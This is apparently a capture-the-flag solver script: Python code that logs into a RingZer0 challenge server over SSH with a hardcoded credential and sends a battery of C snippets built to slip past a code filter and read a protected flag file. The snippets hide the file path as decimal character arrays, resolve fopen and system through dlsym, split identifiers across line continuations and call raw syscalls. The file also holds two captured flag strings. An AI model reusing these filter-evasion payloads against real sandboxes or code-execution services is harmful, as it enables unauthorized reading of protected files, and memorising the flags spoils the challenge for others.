#!/usr/bin/env python3
import re
import sys
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")


def recv_all(chan, wait=0.7, limit=200000):
    end = time.time() + wait
    data = b""
    while time.time() < end and len(data) < limit:
        if chan.recv_ready():
            data += chan.recv(8192)
            end = time.time() + wait
        else:
            time.sleep(0.04)
    return data.decode("utf-8", "replace")


def connect(user, password, port):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=port,
        username=user,
        password=password,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        banner_timeout=20,
        auth_timeout=20,
    )
    chan = client.invoke_shell(width=180, height=80)
    chan.settimeout(4)
    return client, chan, recv_all(chan, 1.1)


def run_payload(user, password, port, payload, wait=1.5):
    client, chan, banner = connect(user, password, port)
    text = banner
    for line in payload.splitlines():
        chan.send(line + "\n")
        text += recv_all(chan, 0.12)
    chan.send("DONE\n")
    text += recv_all(chan, wait)
    client.close()
    return text


def show(label, text):
    print(f"===== {label} =====")
    print(text)
    flags = FLAG_RE.findall(text)
    if flags:
        print(f"FLAGS={flags}")


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "probe3"
    f1 = "FLAG-ql3mI2Z8fGq56kK5QdwK8oMxgWwvji8R"
    f2 = "FLAG-0416ewrN2o058901Aqf4w9hsyH0dfqzd"
    tests = {
        "hello": 'printf("HELLO\\\\n");',
        "puts": 'puts("HELLO");',
        "include": '#include <stdio.h>\nprintf("INC\\\\n");',
        "charpath": 'char p[]="/home/level3/flag.txt"; printf("%s\\\\n", p);',
        "slashless": 'char p[]={47,104,111,109,101,47,108,101,118,101,108,51,47,102,108,97,103,46,116,120,116,0}; puts(p);',
        "open_num": 'char p[]={47,104,111,109,101,47,108,101,118,101,108,51,47,102,108,97,103,46,116,120,116,0}; int fd=open(p,0); printf("fd=%d\\\\n", fd);',
        "read_num": 'char p[]={47,104,111,109,101,47,108,101,118,101,108,51,47,102,108,97,103,46,116,120,116,0}; int fd=open(p,0); char b[128]; int n=read(fd,b,127); printf("n=%d\\\\n", n); if(n>0){b[n]=0; printf("%s\\\\n", b);}',
        "syscall_num": 'long syscall(long n,...); char p[]={47,104,111,109,101,47,108,101,118,101,108,51,47,102,108,97,103,46,116,120,116,0}; long fd=syscall(2,p,0); char b[128]; long n=syscall(0,fd,b,127); if(n>0){b[n]=0; syscall(1,1,b,n);}',
        "fopen_num": 'char p[]={47,104,111,109,101,47,108,101,118,101,108,51,47,102,108,97,103,46,116,120,116,0}; FILE *f=fopen(p,"r"); printf("f=%p\\\\n", f); char b[128]; if(f){int n=fread(b,1,127,f); b[n]=0; puts(b);}',
        "system_num": 'char c[]={47,98,105,110,47,99,97,116,32,47,104,111,109,101,47,108,101,118,101,108,51,47,102,108,97,103,46,116,120,116,0}; system(c);',
        "dlsym_fopen_fgets": 'void *dlsym(void *, const char *); char n[]={102,111,112,101,110,0}; FILE *(*fo)(char*,char*)=dlsym(0,n); char p[]={47,104,111,109,101,47,108,101,118,101,108,51,47,102,108,97,103,46,116,120,116,0}; char m[]={114,0}; FILE *f=fo(p,m); char b[128]; if(fgets(b,128,f)){puts(b);}',
        "dlsym_system": 'void *dlsym(void *, const char *); char n[]={115,121,115,116,101,109,0}; int (*f)(char*)=dlsym(0,n); char c[]={47,98,105,110,47,99,97,116,32,47,104,111,109,101,47,108,101,118,101,108,51,47,102,108,97,103,46,116,120,116,0}; f(c);',
        "execl_cat": 'char c[]={47,98,105,110,47,99,97,116,0}; char p[]={47,104,111,109,101,47,108,101,118,101,108,51,47,102,108,97,103,46,116,120,116,0}; execl(c,c,p,0);',
        "spliced_fopen": 'char p[]={47,104,111,109,101,47,108,101,118,101,108,51,47,102,108,97,103,46,116,120,116,0}; FILE *f=fo\\\npen(p,"r"); char b[128]; if(fgets(b,128,f)){puts(b);}',
        "spliced_open_read": 'char p[]={47,104,111,109,101,47,108,101,118,101,108,51,47,102,108,97,103,46,116,120,116,0}; int fd=op\\\nen(p,0); char b[128]; int n=re\\\nad(fd,b,127); if(n>0){b[n]=0; puts(b);}',
    }
    if mode == "probe3":
        for name, payload in tests.items():
            text = run_payload("level3", f2, 10230, payload)
            show(name, text)
    else:
        raise SystemExit(f"unknown mode {mode}")


if __name__ == "__main__":
    raise SystemExit(main())
